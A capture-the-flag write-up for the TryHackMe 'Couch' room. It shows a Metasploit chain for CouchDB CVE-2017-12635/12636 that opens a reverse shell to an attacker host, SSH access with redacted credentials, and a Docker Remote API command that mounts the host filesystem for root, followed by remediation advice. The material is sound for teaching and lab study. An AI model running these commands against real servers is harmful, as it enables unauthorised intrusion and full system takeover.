# TryHackMe — Couch

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Skills:** CouchDB 1.6.1 authentication bypass / RCE (CVE-2017-12635 & CVE-2017-12636), filesystem credential hunting, exposed Docker Remote API (TCP 2375) abuse

> This writeup redacts/masks credential and flag values, keeping the method visible without handing over the room's answer directly.

## Summary

Couch is an easy-rated Linux room centered entirely on **Apache CouchDB 1.6.1**, a NoSQL database with a well-known, chained vulnerability pair: an authentication bypass (CVE-2017-12635) that lets an unprivileged request create an "admin" user, combined with a command execution flaw (CVE-2017-12636) that lets an authenticated admin run arbitrary OS commands via CouchDB's query server configuration. A ready-made Metasploit module automates this chain for an immediate root-on-the-box-level shell as the service user. From there, filesystem enumeration reveals valid SSH credentials, and privilege escalation is as simple as replaying a Docker command left in the user's own `.bash_history` — an exposed, unauthenticated Docker Remote API bound to localhost.

## Enumeration

### Nmap

```
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10
5984/tcp open  http    CouchDB httpd 1.6.1 (Erlang OTP/18)
```

CouchDB's own root endpoint confirms its version directly in a JSON banner:

```json
{"couchdb":"Welcome","version":"1.6.1","vendor":{"version":"16.04","name":"Ubuntu"}}
```

## Initial Access

### CVE-2017-12635 / CVE-2017-12636 — CouchDB Authentication Bypass & RCE

CouchDB 1.6.1 (and other versions prior to the 2017 patches) is vulnerable to a two-part exploit chain:

- **CVE-2017-12635**: Due to how CouchDB's REST API parses JSON differently depending on the underlying JSON parser's handling of duplicate keys, a specially crafted request can create a new user with administrative (`_admin`) rights, bypassing the intended role restrictions entirely.
- **CVE-2017-12636**: Once authenticated as an admin, CouchDB's `_config` API allows modifying the server's query server configuration — and since CouchDB can execute arbitrary external OS commands as part of its "query server" mechanism for custom view functions, an admin can abuse this to execute arbitrary shell commands on the host.

A ready-made Metasploit module automates the entire chain:

```
msfconsole
search couchdb
use exploit/linux/http/couchdb_cookie_auth_bypass
# (or the equivalent combined RCE module, depending on the Metasploit version)
set RHOSTS <target-ip>
set RPORT 5984
set LHOST <attacker-ip>
run
```

Running the exploit returned a shell running as the CouchDB service account. `user.txt` was retrieved from the relevant home directory.

### Credential Discovery

Browsing the filesystem revealed valid SSH credentials for a local user:

```
atena : [REDACTED]
```

```bash
ssh atena@<target-ip>
```

This provided a proper interactive shell as **`atena`**.

## Privilege Escalation

Reviewing the user's own command history:

```bash
cat ~/.bash_history
```

revealed a previously-run Docker command, suggesting the user had already discovered (and used) a privilege escalation path themselves:

```bash
docker -H 127.0.0.1:2375 run --rm -it --privileged --net=host -v /:/mnt alpine
```

This command connects to a **Docker daemon's Remote API**, listening on TCP port 2375 — the default port for unauthenticated, unencrypted Docker remote access. Since this interface requires no authentication whatsoever when enabled this way, anyone who can reach it (here, from `localhost`, which the compromised account can) can launch arbitrary containers, including **privileged** ones with the host's entire root filesystem bind-mounted in.

### Exploitation

Running the exact command found in the history (or, for a cleaner interactive shell, appending a `chroot` into the mounted host filesystem):

```bash
docker -H 127.0.0.1:2375 run -it --rm -v /:/mnt --privileged alpine chroot /mnt sh
```

This launched a privileged Alpine container with the full host filesystem mounted, and `chroot`-ing into it provided a shell operating with full root access to the actual host — not just the container:

```bash
id
```

```
uid=0(root) gid=0(root) ...
```

`root.txt` was retrieved from the host's actual `/root` directory (reachable as `/mnt/root/root.txt` before the `chroot`, or directly at `/root/root.txt` after it), confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2017-12635 (CouchDB auth bypass) | Inconsistent JSON parsing between CouchDB's Erlang backend and its Node.js-based validation layer allowed privilege escalation via duplicate JSON keys | Patch CouchDB to 1.6.1+ with the official fix (or upgrade to a current, maintained version), which unifies JSON parsing behavior |
| CVE-2017-12636 (CouchDB RCE) | The `_config` API allowed an admin to modify query server settings to achieve arbitrary command execution | Apply the corresponding patch; restrict `_config` API access and avoid exposing CouchDB admin interfaces to untrusted networks |
| Command/credential history retained in `.bash_history` | A sensitive Docker command (effectively a root-equivalent access method) was left in plaintext shell history | Clear sensitive commands from shell history, or avoid running privilege-escalating commands interactively where history is retained; use `HISTCONTROL=ignorespace` or similar to avoid logging sensitive commands |
| Unauthenticated Docker Remote API (TCP 2375) | The Docker daemon's remote API was enabled without TLS/authentication, even if only reachable from localhost | Never enable the Docker Remote API without TLS client certificate authentication; prefer the Unix socket (`/var/run/docker.sock`) with proper group-based access control instead of a network-exposed port |

## Tools Used

- `nmap` — port/service scanning
- Metasploit (`couchdb` modules) — CVE-2017-12635/12636 exploitation chain
- `ssh` — remote access with recovered credentials
- Docker Remote API (`docker -H`) — privilege escalation via an exposed, unauthenticated daemon socket
